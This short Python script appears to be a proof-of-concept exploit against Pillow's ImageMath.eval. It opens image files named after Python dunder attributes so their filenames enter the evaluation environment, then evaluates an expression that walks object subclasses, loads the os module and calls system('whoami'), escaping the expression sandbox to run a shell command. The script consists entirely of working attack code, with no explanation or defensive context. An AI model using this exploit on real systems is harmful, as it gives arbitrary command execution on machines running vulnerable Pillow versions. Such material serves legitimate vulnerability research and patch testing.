from PIL import Image, ImageMath

image1 = Image.open('__class__')
print(image1)
image2 = Image.open('__bases__')
image3 = Image.open('__subclasses__')
image4 = Image.open('load_module')
image5 = Image.open('system')

expression = "().__class__.__bases__[0].__subclasses__()[104].load_module('os').system('whoami')"

environment = {
    image1.filename: image1,
    image2.filename: image2,
    image3.filename: image3,
    image4.filename: image4,
    image5.filename: image5
}

ImageMath.eval(expression, **environment)